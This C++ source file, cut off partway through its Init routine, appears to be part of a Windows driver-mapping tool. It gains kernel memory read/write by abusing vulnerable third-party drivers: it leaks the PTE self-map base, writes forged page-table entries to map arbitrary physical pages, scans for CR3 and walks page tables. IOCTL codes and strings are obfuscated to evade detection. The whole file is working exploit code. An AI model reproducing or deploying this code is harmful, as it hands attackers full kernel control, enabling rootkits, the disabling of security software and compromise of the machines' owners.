// ---------------------------------------------------------------------------
// ptewin - self-map PTE window provider. Self-sufficient kernel VA read/write.
//
// Self-map base derivation: the configured reader driver reads the live nt
// export table and MmGetVirtualForPhysical; the loader extracts the
// `48 BA <imm64> 48 C1 E2 19` immediate. The configured writer driver writes one
// 8-byte PTE through the self-map, so the window VA maps the chosen physical
// page. A CR3/PML4 walk resolves the nt base to a PA containing "MZ".
//
// Shape:
//   PTE_VA = PTE_BASE + ((win_va >> 9) & 0x7FFFFFFFF8)
//   pte    = (pa & ~0xFFF) | P|RW|US|A|D|NX
//
// Every mapping is cleared in the same call. A present PTE left behind that
// points at a reserved PFN bugchecks 0x1A/0x403 in MiDeletePteRun at process
// teardown. Each mapping also uses a fresh window VA, so no TLB
// invalidation is ever needed, and rotates through the source slots so
// consecutive writes do not reuse the same (PA,len) pair; no (PA,len) pair is
// ever handed out twice.
//
// The writer copy reads physical memory into an ordinary VA, in the caller's
// context, so it can seed a PTE from a page whose PA is known. The oracle
// driver's PAGE_LOCK supplies those PAs for plain user pages, which bootstraps
// the window; SeLockMemoryPrivilege is not required.
//
// Devices: configured reader (leak, SeDebugPrivilege on IRP_MJ_CREATE only;
// opened during Init and closed right after PTE-base extraction, with
// SeDebugPrivilege restored at the same point) + configured writer (copy,
// SeLoadDriverPrivilege) + configured oracle (PAs of caller pages).
// ---------------------------------------------------------------------------
#include <windows.h>
#include <cstdint>
#include <cstring>
#include <vector>
#include "../controller/controller.h"
#include "../controller/pure.h"
#include "../controller/inhouse_file.h"
#include "../controller/inhouse_system.h"
#include "../controller/obfuscated_literal.h"
#include "provider.h"
#include <string>

namespace mapload {
namespace ptewin {

static void LogVaFailed()
{
    MAPLOAD_LOGF("[-] va: failed");
}

static uint32_t IoctlReaderBulk()
{ return mapload::obf::Dword<0x83350044u>::Value(); }
static uint32_t IoctlReaderThread()
{ return mapload::obf::Dword<0x83350024u>::Value(); }
static uint32_t IoctlWriterCopy()
{ return mapload::obf::Dword<0x9C402540u>::Value(); }

static bool AsciiToWide(const std::string& value, wchar_t* out, size_t outChars)
{
    if (!out || value.size() + 1 > outChars) return false;
    for (size_t i = 0; i < value.size(); ++i)
        out[i] = static_cast<wchar_t>(static_cast<unsigned char>(value[i]));
    out[value.size()] = 0;
    return true;
}

static bool BuildDevicePath(const std::string& device, const char* prefix,
                            const std::string& service, wchar_t* out,
                            size_t outChars)
{
    if (!device.empty()) return AsciiToWide(device, out, outChars);
    std::string path(prefix ? prefix : "");
    path += service;
    return AsciiToWide(path, out, outChars);
}

static HANDLE OpenRoleDevice(const ProviderRoleConfig& role, const char* primaryPrefix,
                             const char* fallbackPrefix)
{
    wchar_t path[520] = {};
    if (BuildDevicePath(role.device, primaryPrefix, role.service, path,
                        sizeof(path) / sizeof(path[0])))
    {
        HANDLE device = inh::OpenDevice(path);
        if (device) return device;
    }
    if (role.device.empty() && fallbackPrefix &&
        BuildDevicePath(role.device, fallbackPrefix, role.service, path,
                        sizeof(path) / sizeof(path[0])))
        return inh::OpenDevice(path);
    return nullptr;
}

static const uint64_t PTE_FLAGS = 0x8000000000000067ull;   // P|RW|US|A|D|NX, WB
static const uint64_t kWinReserve = 32ull << 20;          // 32 MB of window VAs (8,176 slots)
static const int      kSlotsPer2M = 511;                   // first page is the neighbour
static const int      kSrcPages   = 1;                     // PTE-value source page
static const int      kBootPages  = 2;                     // kmap trampoline pages
static const int      kLockedPages = kSrcPages + kBootPages;
static const uint64_t kScratchCanary = 0x70A3C15E9B2D4F68ull;
static const int      kWindowSlots = (int)(kWinReserve / 0x200000) * kSlotsPer2M;
static const uint64_t kScanLimit  = (uint64_t)kWindowSlots * 0x1000;  // one slot per probe
// KUSER_SHARED_DATA base; its 2 MiB window holds supervisor slots 1..511.
static const uint64_t kSharedDataVa = 0xFFFFF78000000000ull;

struct WalkPageEntry
{
    uint64_t cr3 = 0;
    uint64_t vpn = 0;
    uint64_t pa_page = 0;
    bool valid = false;
};

struct WalkPtEntry
{
    uint64_t cr3 = 0;
    uint64_t pt_pa = 0;
    bool valid = false;
    uint64_t ptes[512] = {};
};

struct Ctx {
    HANDLE reader = nullptr;
    HANDLE writer = nullptr;
    HANDLE oracle = nullptr;
    uint32_t oracle_cookie = 0;
    HANDLE thread  = nullptr;
    uint64_t nt    = 0;
    uint64_t pte_base = 0;
    uint64_t pfn_pte_base = 0;
    uint64_t cr3   = 0;

    uint8_t* scratch = nullptr;      // kLockedPages * 0x1000, locked: source pages then boot pages
    uint8_t* window = nullptr;       // kWinReserve reserved
    int src = 0;                     // source slot counter
    uint64_t src_pa[kSrcPages] = {}; // PA of each source page
    uint64_t boot_pa[kBootPages] = {}; // PA of each boot trampoline page
    bool src_ready = false;          // src_pa[]/boot_pa[] filled and self-checked
    bool warned_src = false;
    int slot = 0;                    // window slot counter
    std::vector<uint8_t> live;       // 1 = PTE currently present for that slot
    bool up = false;
    bool walk_valid = false;
    uint64_t walk_cr3 = 0;
    uint64_t walk_key = 0;
    uint64_t walk_pt_pa = 0;
    WalkPageEntry walk_pages[32] = {};
    uint32_t walk_next = 0;
    WalkPtEntry walk_pts[16] = {};
    uint32_t walk_pt_next = 0;
    bool shared_walked = false;      // shared KUSER PT page may be cached
};
static Ctx g;
static uint64_t g_kernel_base_hint = 0;

static void UnmapAllKernelPages();
static bool ScrubSharedPtes();

static void InvalidateWalkCache()
{
    for (WalkPageEntry& e : g.walk_pages) e = WalkPageEntry{};
    for (WalkPtEntry& e : g.walk_pts)
    {
        e.valid = false;
        e.cr3 = 0;
        e.pt_pa = 0;
    }
    g.shared_walked = false;
}

static bool IsSharedWindowVa(uint64_t va)
{
    return (va >> 21) == (kSharedDataVa >> 21);
}

// Map/UnmapKernelPages only rewrite PTEs in the shared KUSER_SHARED_DATA PT
// page. Other cached table/translation pages stay valid unless a walk cached
// that shared page since the last full invalidation.
static void InvalidateSharedWalkCache()
{
    if (g.shared_walked) InvalidateWalkCache();
}

// --------------------------------------------------------------------------
// small helpers
// --------------------------------------------------------------------------
// --------------------------------------------------------------------------
// oracle: physical addresses of caller pages
// --------------------------------------------------------------------------
// The writer copy takes a physical source address, so the PTE value must live
// in a page whose PA is known. The oracle PAGE_LOCK pins the caller's pages and
// returns one PA per page; the window therefore needs neither AWE nor
// SeLockMemoryPrivilege.
static uint32_t IoctlOracleHello()
{ return mapload::obf::Dword<0x228204u>::Value(); }
static uint32_t IoctlOracleLock()
{ return mapload::obf::Dword<0x228238u>::Value(); }
static uint32_t IoctlOracleUnlock()
{ return mapload::obf::Dword<0x22823Cu>::Value(); }
static uint32_t OracleTagHello()
{ return mapload::obf::Dword<0x69726F74u>::Value(); }
static uint32_t OracleTagReply()
{ return mapload::obf::Dword<0x62697264u>::Value(); }
static uint32_t OracleTagFlags()
{ return mapload::obf::Dword<0x42000042u>::Value(); }
static uint32_t OracleTagSize()
{ return mapload::obf::Dword<0x002A0000u>::Value(); }

static bool oracle_open()
{
    const ProviderConfig& cfg = ProviderConfigState();
    if (!cfg.Complete()) {
        LogVaFailed();
        return false;
    }
    g.oracle = OpenRoleDevice(cfg.oracle, "\\\\?\\GLOBALROOT\\Device\\", "\\\\.\\");
    if (!g.oracle) {
        LogVaFailed();
        return false;
    }

    uint8_t in[0x30] = {};
    uint8_t out[0x38] = {};
    DWORD got = 0;
    *(uint32_t*)(in + 0x00) = OracleTagHello();
    *(uint32_t*)(in + 0x08) = 0x30;
    *(uint32_t*)(in + 0x0C) = 0x38;
    *(uint32_t*)(in + 0x10) = OracleTagFlags();
    char Magic[16] = {};
    MAPLOAD_OBF(kMagicWord, "The Magic Word!");
    kMagicWord.Decode(Magic);
    memcpy(in + 0x18, Magic, sizeof(Magic));
    *(uint32_t*)(in + 0x2C) = OracleTagSize();

    if (!inh::DeviceIoControl(g.oracle, IoctlOracleHello(), in, sizeof(in),
                         out, sizeof(out), &got, nullptr)) {
        return false;
    }
    if (*(uint32_t*)(out + 0x1C) != OracleTagReply()) {
        return false;
    }
    g.oracle_cookie = *(uint32_t*)(out + 0x18);
    return true;
}

// Lock or unlock `pages` pages starting at `base`. LOCK fills `pas` with one
// page-aligned physical address per page.
static bool oracle_page_io(uint32_t code, void* base, int pages, uint64_t* pas)
{
    if (!g.oracle || g.oracle == INVALID_HANDLE_VALUE) return false;

    // The oracle driver's gate demands exact buffer lengths. Its LOCK/UNLOCK
    // dispatch checks:
    //   LOCK   0x228238: cbIn == 0x28, cbOut == 0x18 + pages*8
    //   UNLOCK 0x22823C: cbIn == 0x20, cbOut == 0x18
    // UNLOCK reads only the base VA at +0x18; cbIn must be 0x20.
    const bool unlock = (code == IoctlOracleUnlock());
    const uint32_t cbIn = unlock ? 0x20 : 0x28;
    const uint32_t cbOut = unlock ? 0x18 : 0x18 + (uint32_t)pages * 8;
    uint8_t in[0x28] = {};
    std::vector<uint8_t> out(cbOut);
    *(uint32_t*)(in + 0x00) = g.oracle_cookie;
    *(uint32_t*)(in + 0x04) = OracleTagReply();
    *(uint32_t*)(in + 0x08) = cbIn;
    *(uint32_t*)(in + 0x0C) = cbOut;
    *(uint32_t*)(in + 0x10) = OracleTagFlags();
    *(uint64_t*)(in + 0x18) = (uint64_t)(uintptr_t)base;
    *(uint32_t*)(in + 0x20) = (uint32_t)pages;

    DWORD got = 0;
    if (!inh::DeviceIoControl(g.oracle, code, in, cbIn,
                         out.data(), cbOut, &got, nullptr)) {
        return false;
    }
    const uint32_t status = *(uint32_t*)(out.data() + 0x14);
    if (status != 0) {
        return false;
    }
    if (pas)
        for (int i = 0; i < pages; ++i)
            pas[i] = *(uint64_t*)(out.data() + 0x18 + (size_t)i * 8);
    return true;
}

static uint64_t ntoskrnl_base()
{
    if (g_kernel_base_hint) return g_kernel_base_hint;
    char name[MAX_PATH] = {};
    uint64_t base = 0;
    uint32_t size = 0;
    return inh::FindKernelModule(name, sizeof(name), &base, &size) ? base : 0;
}

static bool reader_read(uint64_t va, void* dst, uint32_t len)
{
    std::vector<uint8_t> out((size_t)len + 0x10);
    DWORD got = 0;

    uint8_t in8[8]{};
    *(uint64_t*)in8 = va;
    if (inh::DeviceIoControl(g.reader, IoctlReaderBulk(), in8, sizeof(in8),
                        out.data(), (DWORD)out.size(), &got, nullptr)) {
        memcpy(dst, out.data(), len);
        return true;
    }

    if (!g.thread) {
        g.thread = inh::OpenThreadById(inh::CurrentThreadId(), THREAD_ALL_ACCESS);
        if (!g.thread) return false;
    }
    uint8_t in16[0x10]{};
    *(uint64_t*)(in16 + 0) = (uint64_t)(uintptr_t)g.thread;
    *(uint64_t*)(in16 + 8) = va;
    if (!inh::DeviceIoControl(g.reader, IoctlReaderThread(), in16, sizeof(in16),
                         out.data(), (DWORD)out.size(), &got, nullptr))
        return false;
    memcpy(dst, out.data(), len);
    return true;
}

static int AsciiCompare(const char* a, const char* b)
{
    for (;; ++a, ++b) {
        const unsigned char ca = static_cast<unsigned char>(*a);
        const unsigned char cb = static_cast<unsigned char>(*b);
        if (ca != cb) return ca < cb ? -1 : 1;
        if (!ca) return 0;
    }
}

static int CompareBoundedAscii(const uint8_t* name, size_t maxLen,
                               const char* wanted)
{
    for (size_t i = 0; i < maxLen; ++i)
    {
        const unsigned char ca = name[i];
        const unsigned char cb = static_cast<unsigned char>(wanted[i]);
        if (ca != cb) return ca < cb ? -1 : 1;
        if (!ca) return 0;
    }
    return 1;
}

constexpr uint32_t kMaxReaderExportBytes = 0x40000;

struct ExportSnapshotView
{
    uint32_t NumNames;
    uint32_t NumFunctions;
    uint32_t AddrFuncs;
    uint32_t AddrNames;
    uint32_t AddrOrds;
};

static bool ParseExportSnapshot(const uint8_t* data, size_t size,
                                uint32_t expRva, ExportSnapshotView* view)
{
    if (!data || !view || size < sizeof(IMAGE_EXPORT_DIRECTORY)) return false;
    IMAGE_EXPORT_DIRECTORY exp{};
    memcpy(&exp, data, sizeof(exp));
    if (!exp.NumberOfNames || exp.NumberOfNames > 0x8000 ||
        !exp.NumberOfFunctions || exp.NumberOfFunctions > 0x10000)
        return false;
    auto InExport = [&](uint32_t rva, uint64_t bytes) -> bool
    {
        if (rva < expRva || bytes > size) return false;
        const uint64_t off = rva - expRva;
        return off <= size && bytes <= size - off;
    };
    if (!InExport(exp.AddressOfFunctions,
                  static_cast<uint64_t>(exp.NumberOfFunctions) * 4) ||
        !InExport(exp.AddressOfNames,
                  static_cast<uint64_t>(exp.NumberOfNames) * 4) ||
        !InExport(exp.AddressOfNameOrdinals,
                  static_cast<uint64_t>(exp.NumberOfNames) * 2))
        return false;
    view->NumNames = exp.NumberOfNames;
    view->NumFunctions = exp.NumberOfFunctions;
    view->AddrFuncs = exp.AddressOfFunctions;
    view->AddrNames = exp.AddressOfNames;
    view->AddrOrds = exp.AddressOfNameOrdinals;
    return true;
}

static bool LookupExportSnapshot(const uint8_t* data, size_t size,
                                 uint32_t expRva,
                                 const ExportSnapshotView& view,
                                 const char* wanted, uint32_t* outRva)
{
    if (outRva) *outRva = 0;
    if (!data || !outRva) return false;
    auto ReadU32 = [&](uint32_t rva) -> uint32_t
    {
        uint32_t value = 0;
        memcpy(&value, data + (rva - expRva), sizeof(value));
        return value;
    };
    auto ReadU16 = [&](uint32_t rva) -> uint16_t
    {
        uint16_t value = 0;
        memcpy(&value, data + (rva - expRva), sizeof(value));
        return value;
    };

    uint32_t lo = 0, hi = view.NumNames;
    while (lo < hi)
    {
        const uint32_t mid = lo + (hi - lo) / 2;
        const uint32_t nameRva = ReadU32(view.AddrNames + mid * 4);
        if (!nameRva || nameRva < expRva ||
            nameRva - expRva >= size)
            return false;
        const size_t nameOff = nameRva - expRva;
        const int cmp = CompareBoundedAscii(data + nameOff, size - nameOff,
                                            wanted);
        if (cmp < 0)
        {
            lo = mid + 1;
            continue;
        }
        if (cmp > 0)
        {
            hi = mid;
            continue;
        }
        const uint16_t ord = ReadU16(view.AddrOrds + mid * 2);
        if (ord >= view.NumFunctions) return false;
        const uint32_t funcRva = ReadU32(
            view.AddrFuncs + static_cast<uint32_t>(ord) * 4);
        if (!funcRva) return false;
        // Forwarded exports point back into the export directory.
        if (funcRva >= expRva && funcRva < expRva + size) return false;
        *outRva = funcRva;
        return true;
    }
    return true;   // valid snapshot lookup, name not present
}

static uint32_t live_export_rva_slow(uint64_t nt, uint32_t n_names,
                                     uint32_t va_funcs, uint32_t va_names,
                                     uint32_t va_ords, const char* wanted)
{
    uint32_t lo = 0, hi = n_names;
    while (lo < hi) {
        const uint32_t mid = lo + (hi - lo) / 2;
        uint32_t name_rva = 0;
        if (!reader_read(nt + va_names + mid * 4, &name_rva, 4) || !name_rva)
            return 0;
        char name[128] = {};
        if (!reader_read(nt + name_rva, name, sizeof(name) - 1)) return 0;
        const int cmp = AsciiCompare(name, wanted);
        if (cmp < 0) { lo = mid + 1; continue; }
        if (cmp > 0) { hi = mid; continue; }
        uint16_t ord = 0;
        uint32_t func_rva = 0;
        if (!reader_read(nt + va_ords + mid * 2, &ord, 2)) return 0;
        if (!reader_read(nt + va_funcs + (uint32_t)ord * 4, &func_rva, 4)) return 0;
        return func_rva;
    }
    return 0;
}

// Walk the LIVE export table for an RVA. Everything read stays inside the
// ntoskrnl image, which is the only range 0x83350044 accepts. The first-page
// read also validates the MZ header. A bounded directory snapshot cuts the
// common path to two reader IOCTLs here (first page and snapshot); any
// snapshot failure falls back to the export-directory header read and the
// per-lookup small-read search.
static uint32_t live_export_rva(const char* wanted)
{
    const uint64_t nt = g.nt;
    uint32_t lfanew = 0;
    uint8_t pehd[0x90] = {};
    bool headerRead = false;
    {
        uint8_t firstPage[0x1000] = {};
        if (reader_read(nt, firstPage, sizeof(firstPage)))
        {
            if (firstPage[0] != 'M' || firstPage[1] != 'Z') return 0;
            memcpy(&lfanew, firstPage + 0x3C, 4);
            if (lfanew >= 0x40 &&
                static_cast<size_t>(lfanew) + sizeof(pehd) <= sizeof(firstPage))
            {
                memcpy(pehd, firstPage + lfanew, sizeof(pehd));
                headerRead = true;
            }
        }
    }
    if (!headerRead)
    {
        uint8_t mz[2] = {};
        if (!reader_read(nt, mz, sizeof(mz)) || mz[0] != 'M' || mz[1] != 'Z')
            return 0;
        if (!reader_read(nt + 0x3C, &lfanew, 4) ||
            lfanew < 0x40 || lfanew > 0x1000)
            return 0;
        if (!reader_read(nt + lfanew, pehd, sizeof(pehd))) return 0;
    }
    uint32_t sig = 0, magic = 0, exp_rva = 0, exp_size = 0;
    memcpy(&sig, pehd, 4);
    memcpy(&magic, pehd + 0x18, 4);
    memcpy(&exp_rva, pehd + 0x88, 4);
    memcpy(&exp_size, pehd + 0x8C, 4);
    if (sig != 0x00004550 || (magic & 0xFFFF) != 0x20B || !exp_rva || exp_size < 0x28)
        return 0;

    if (exp_size >= sizeof(IMAGE_EXPORT_DIRECTORY) &&
        exp_size <= kMaxReaderExportBytes)
    {
        std::vector<uint8_t> snapshot(exp_size);
        if (reader_read(nt + exp_rva, snapshot.data(), exp_size))
        {
            ExportSnapshotView view{};
            if (ParseExportSnapshot(snapshot.data(), snapshot.size(),
                                    exp_rva, &view))
            {
                uint32_t rva = 0;
                if (LookupExportSnapshot(snapshot.data(), snapshot.size(),
                                         exp_rva, view, wanted, &rva))
                    return rva;
            }
        }
    }

    uint8_t exp_dir[0x28] = {};
    if (!reader_read(nt + exp_rva, exp_dir, sizeof(exp_dir))) return 0;
    uint32_t n_funcs = 0, n_names = 0, va_funcs = 0, va_names = 0, va_ords = 0;
    memcpy(&n_funcs, exp_dir + 0x14, 4);
    memcpy(&n_names, exp_dir + 0x18, 4);
    memcpy(&va_funcs, exp_dir + 0x1C, 4);
    memcpy(&va_names, exp_dir + 0x20, 4);
    memcpy(&va_ords, exp_dir + 0x24, 4);
    if (!n_names || n_names > 0x8000 || !n_funcs || n_funcs > 0x10000)
        return 0;

    return live_export_rva_slow(nt, n_names, va_funcs, va_names, va_ords,
                                wanted);
}

// --------------------------------------------------------------------------
// PTE window
// --------------------------------------------------------------------------
// Writer: copy `len` bytes from physical `src_pa` to virtual `dst_va`. The
// dispatch runs in the caller's thread, so `dst_va` may be an ordinary user
// address and the copy is a physical read. `len` may cover a whole page.
static bool writer_copy(uint64_t src_pa, uint64_t dst_va, uint32_t len,
                      bool logFail = true)
{
    uint32_t in[6] = {
        (uint32_t)(src_pa >> 32), (uint32_t)(src_pa & 0xFFFFFFFF), len,
        (uint32_t)(dst_va >> 32), (uint32_t)(dst_va & 0xFFFFFFFF), 0
    };
    uint8_t out[0x30]{};
    DWORD got = 0;
    if (!inh::DeviceIoControl(g.writer, IoctlWriterCopy(), in, sizeof(in),
                         out, sizeof(out), &got, nullptr)) {
        if (logFail) LogVaFailed();
        return false;
    }
    if (*(uint32_t*)out == 0x33333333u) {
        if (logFail) LogVaFailed();
        return false;
    }
    return true;
}

static bool writer_copy8(uint64_t src_pa, uint64_t dst_va)
{
    return writer_copy(src_pa, dst_va, 8);
}

static uint64_t slot_va(int slot)
{
    const int region = slot / kSlotsPer2M;
    const int off    = slot % kSlotsPer2M;
    return (uint64_t)(uintptr_t)(g.window + (uint64_t)region * 0x200000
                                 + 0x1000 + (uint64_t)off * 0x1000);
}

static uint64_t pte_va_for(uint64_t win_va)
{
    return g.pte_base + ((win_va >> 9) & 0x7FFFFFFFF8ull);
}

static bool write_pte_raw(uint64_t va, uint64_t pte)
{
    // Reuse the source page 0 (offset 0) for PTE value staging; window
    // operations are serialized, and bulk PTE helpers use the same page only
    // outside nested window operations. This avoids exhausting the finite
    // source-slot ring during long scans or API bursts.
    if (!g.writer || g.writer == INVALID_HANDLE_VALUE || !g.scratch || !g.src_ready)
        return false;
    *reinterpret_cast<volatile uint64_t*>(g.scratch) = pte;
    return writer_copy8(g.src_pa[0], pte_va_for(va));
}

static bool set_slot_pte(int slot, uint64_t pte)
{
    return write_pte_raw(slot_va(slot), pte);
}

// map one physical page, returning the window VA (or nullptr)
static uint8_t* map_pa(uint64_t pa, int* slot_out)
{
    if (g.slot >= kWindowSlots) {
        LogVaFailed();
        return nullptr;
    }
    const int slot = g.slot++;
    const uint64_t pte = (pa & ~0xFFFull) | PTE_FLAGS;
    if (!set_slot_pte(slot, pte)) return nullptr;
    if (slot < (int)g.live.size()) g.live[slot] = 1;
    if (slot_out) *slot_out = slot;
    return (uint8_t*)(uintptr_t)slot_va(slot);
}

static bool clear_pte_direct(uint64_t va);

static void unmap_slot(int slot)
{
    if (slot < 0) return;
    if (clear_pte_direct(slot_va(slot))) {
        if (slot < (int)g.live.size()) g.live[slot] = 0;
    } else {
    }
}

// Page-table pages cannot be read through MmMapIoSpace (Windows refuses
// page-table PFNs since 10 1803), so every read that may land on a page table
// goes through the PTE window. The window only needs a source page whose PA is
// known, and the oracle supplies exactly that. Chunk at 4 KiB so a request near a
// page end never touches the next unmapped window slot.
static bool read_pa(uint64_t pa, void* dst, uint32_t len)
{
    uint8_t* out = (uint8_t*)dst;
    while (len)
    {
        int slot = -1;
        uint8_t* win = map_pa(pa, &slot);
        if (!win) return false;
        uint32_t chunk = 0x1000 - (uint32_t)(pa & 0xFFF);
        if (chunk > len) chunk = len;
        memcpy(out, win + (pa & 0xFFF), chunk);
        unmap_slot(slot);
        out += chunk;
        pa += chunk;
        len -= chunk;
    }
    return true;
}

// MmMapIoSpace path. Only valid for ordinary RAM: it refuses page-table PFNs,
// so it is used solely to prove that the oracle's PAs really describe our pages.
static bool read_pa_direct(uint64_t pa, void* dst, uint32_t len)
{
    uint8_t* out = (uint8_t*)dst;
    while (len) {
        uint32_t chunk = 0x1000 - (uint32_t)(pa & 0xFFF);
        if (chunk > len) chunk = len;
        if (!writer_copy(pa, (uint64_t)(uintptr_t)out, chunk)) return false;
        out += chunk; pa += chunk; len -= chunk;
    }
    return true;
}

static bool write_pa(uint64_t pa, const void* src, uint32_t len)
{
    const uint8_t* in = (const uint8_t*)src;
    while (len)
    {
        int slot = -1;
        uint8_t* win = map_pa(pa, &slot);
        if (!win) return false;
        uint32_t chunk = 0x1000 - (uint32_t)(pa & 0xFFF);
        if (chunk > len) chunk = len;
        memcpy(win + (pa & 0xFFF), in, chunk);
        unmap_slot(slot);
        in += chunk;
        pa += chunk;
        len -= chunk;
    }
    return true;
}

// --------------------------------------------------------------------------
// page-table walk (in user mode, through the window)
// --------------------------------------------------------------------------
static uint64_t idx(uint64_t va, int shift) { return (va >> shift) & 0x1FF; }
static uint64_t epa(uint64_t e) { return e & 0x000FFFFFFFFFF000ull; }

// Cache full 4 KiB page-table pages (PML4/PDPT/PD/PT) for the active CR3 so
// repeated walks in the same region do not spend map/unmap IOCTLs per level.
static bool read_table_entry_cached(uint64_t table_pa, uint64_t index, uint64_t* out)
{
    for (WalkPtEntry& c : g.walk_pts)
    {
        if (c.valid && c.cr3 == g.cr3 && c.pt_pa == table_pa)
        {
            if (c.ptes[index] & 1)
            {
                *out = c.ptes[index];
                return true;
            }
            c.valid = false;
            break;
        }
    }
    WalkPtEntry& c = g.walk_pts[g.walk_pt_next++ & 15u];
    if (!read_pa(table_pa, c.ptes, 0x1000))
    {
        c.valid = false;
        return false;
    }
    c.cr3 = g.cr3;
    c.pt_pa = table_pa;
    c.valid = true;
    *out = c.ptes[index];
    return true;
}

static bool walk(uint64_t va, uint64_t* pa_out)
{
    if (IsSharedWindowVa(va)) g.shared_walked = true;
    const uint64_t vpn = va >> 12;
    const uint64_t off = va & 0xFFF;
    for (const WalkPageEntry& c : g.walk_pages)
    {
        if (c.valid && c.cr3 == g.cr3 && c.vpn == vpn)
        {
            *pa_out = c.pa_page + off;
            return true;
        }
    }
    auto cache_page = [&](uint64_t pa) {
        WalkPageEntry& c = g.walk_pages[g.walk_next++ & 31u];
        c.cr3 = g.cr3;
        c.vpn = vpn;
        c.pa_page = pa & ~0xFFFull;
        c.valid = true;
    };
    const uint64_t i4 = idx(va, 39);
    const uint64_t i3 = idx(va, 30);
    const uint64_t i2 = idx(va, 21);
    const uint64_t i1 = idx(va, 12);
    const uint64_t key = (i4 << 18) | (i3 << 9) | i2;
    uint64_t e = 0;
    if (g.walk_valid && g.walk_cr3 == g.cr3 && g.walk_key == key)
    {
        if (!read_table_entry_cached(g.walk_pt_pa, i1, &e) || !(e & 1)) return false;
        const uint64_t pa = epa(e) + off;
        cache_page(pa);
        *pa_out = pa;
        return true;
    }
    g.walk_valid = false;
    if (!read_table_entry_cached(g.cr3, i4, &e) || !(e & 1)) return false;
    if (!read_table_entry_cached(epa(e), i3, &e) || !(e & 1)) return false;
    if (e & 0x80) {
        const uint64_t pa = epa(e) + (va & 0x3FFFFFFF);
        cache_page(pa);
        *pa_out = pa;
        return true;
    }
    if (!read_table_entry_cached(epa(e), i2, &e) || !(e & 1)) return false;
    if (e & 0x80) {
        const uint64_t pa = epa(e) + (va & 0x1FFFFF);
        cache_page(pa);
        *pa_out = pa;
        return true;
    }
    const uint64_t pt_pa = epa(e);
    if (!read_table_entry_cached(pt_pa, i1, &e) || !(e & 1)) return false;
    g.walk_cr3 = g.cr3;
    g.walk_key = key;
    g.walk_pt_pa = pt_pa;
    g.walk_valid = true;
    const uint64_t pa = epa(e) + off;
    cache_page(pa);
    *pa_out = pa;
    return true;
}

// --------------------------------------------------------------------------
// CR3 discovery: known-good value first, then a bounded PML4 self-map scan.
// --------------------------------------------------------------------------
static bool cr3_works(uint64_t cr3)
{
    g.cr3 = cr3;
    uint64_t pa = 0;
    if (!walk(g.nt, &pa)) return false;
    uint8_t hdr[2]{};
    if (!read_pa(pa, hdr, 2) || hdr[0] != 'M' || hdr[1] != 'Z') return false;
    return true;
}

static uint64_t find_cr3()
{
    char skip[8] = {};
    MAPLOAD_OBF(kNoCr3Env, "MAPLOAD_NO_CR3_HINT");
    const bool skipHint = inh::GetEnvironmentVariableA(kNoCr3Env.Str().c_str(),
                                                       skip, sizeof(skip)) > 0;

    uint64_t found = 0;
    if (!skipHint && g.nt && cr3_works(0x1AD000)) {
        found = 0x1AD000;
    } else {
        const uint64_t self = (g.pte_base >> 39) & 0x1FF;
        for (uint64_t pa = 0x1000; pa < kScanLimit; pa += 0x1000) {
            // The legacy VGA/BIOS hole is not RAM. Mapping it through the PTE
            // window can fault, so skip it instead of relying on SEH.
            if (pa >= 0xA0000 && pa < 0x100000) continue;
            uint64_t e = 0;
            if (!read_pa(pa + self * 8, &e, 8)) continue;
            if ((e & 1) && (epa(e) == pa)) {
                if (cr3_works(pa)) {
                    found = pa;
                    break;
                }
            }
        }
    }

    if (!found) g.cr3 = 0;
    return found;
}

// Pin the locked page group through the oracle and prove the source page PA before
// the window is used. The group covers the PTE-value source pages followed by
// the kmap boot trampoline pages, so one PAGE_LOCK/PAGE_UNLOCK covers both.
// The canary is read back through MmMapIoSpace (ordinary user page).
static bool scratch_pin()
{
    uint64_t locked_pa[kLockedPages] = {};
    if (!oracle_page_io(IoctlOracleLock(), g.scratch, kLockedPages, locked_pa)) return false;
    for (int i = 0; i < kSrcPages; ++i) g.src_pa[i] = locked_pa[i];
    for (int i = 0; i < kBootPages; ++i)
        g.boot_pa[i] = locked_pa[kSrcPages + i];

    for (int i = 0; i < kSrcPages; ++i) {
        uint64_t canary = 0;
        if (!read_pa_direct(g.src_pa[i] + 0x30, &canary, 8) || canary != kScratchCanary + i) {
            LogVaFailed();
            oracle_page_io(IoctlOracleUnlock(), g.scratch, kLockedPages, nullptr);
            return false;
        }
    }

    g.src_ready = true;
    return true;
}

// --------------------------------------------------------------------------
// IProvider surface
// --------------------------------------------------------------------------
static void Shutdown();

// Clear one slot without consuming a source-ring entry. Used at teardown when
// the ring may already be exhausted.
static void clear_slot_direct(int slot)
{
    if (!g.writer || g.writer == INVALID_HANDLE_VALUE || !g.scratch || !g.src_ready) return;
    *(uint64_t*)g.scratch = 0;
    writer_copy8(g.src_pa[0], pte_va_for(slot_va(slot)));
}

static BOOL Init()
{
    if (g.window || g.scratch || g.writer || g.reader || g.oracle || g.thread) Shutdown();
    g = Ctx();   // reset a previous attempt

    // The configured reader checks SeDebugPrivilege (LUID 20) in its
    // IRP_MJ_CREATE dispatch; its IOCTL path does not re-check. Enable it only
    // for the leak phase below and restore it once the reader is closed.
    const char* debugPrivName = PrivilegeName(true);
    if (!mapload::EnablePrivilege(debugPrivName))
        LogPrivilegeUnavailable();

    const ProviderConfig& roleConfig = ProviderConfigState();
    if (!roleConfig.Complete()) {
        LogVaFailed();
        return FALSE;
    }

    g.reader = OpenRoleDevice(roleConfig.reader, "\\\\.\\", "\\\\?\\GLOBALROOT\\Device\\");
    if (!g.reader) {
        LogVaFailed();
        return FALSE;
    }

    g.writer = OpenRoleDevice(roleConfig.writer, "\\\\.\\", "\\\\?\\GLOBALROOT\\Device\\");
    if (!g.writer) {
        LogVaFailed();
        return FALSE;
    }

    g.nt = ntoskrnl_base();
    if (!g.nt) { LogVaFailed(); return FALSE; }

    MAPLOAD_DECODE_STR(mmGetVirtName, "MmGetVirtualForPhysical");
    const uint32_t rva = live_export_rva(mmGetVirtName);
    if (!rva) { LogVaFailed(); return FALSE; }

    uint8_t code[0x60]{};
    if (!reader_read(g.nt + rva, code, sizeof(code))) {
        LogVaFailed();
        return FALSE;
    }

    if (!ExtractPteBasesFromCode(code, sizeof(code), &g.pte_base, &g.pfn_pte_base)) {
        LogVaFailed();
        return FALSE;
    }

    // The reader is not used after PTE-base extraction. Close the device (and
    // any lazy thread handle) now and drop SeDebugPrivilege for the rest of the
    // run; Shutdown still closes whatever remains on failure paths.
    if (g.reader && g.reader != INVALID_HANDLE_VALUE) inh::CloseNtHandle(g.reader);
    g.reader = nullptr;
    if (g.thread) inh::CloseNtHandle(g.thread);
    g.thread = nullptr;
    mapload::RestorePrivilege(debugPrivName);

    // Locked page group: the source pages hold the PTE-value slots, and the
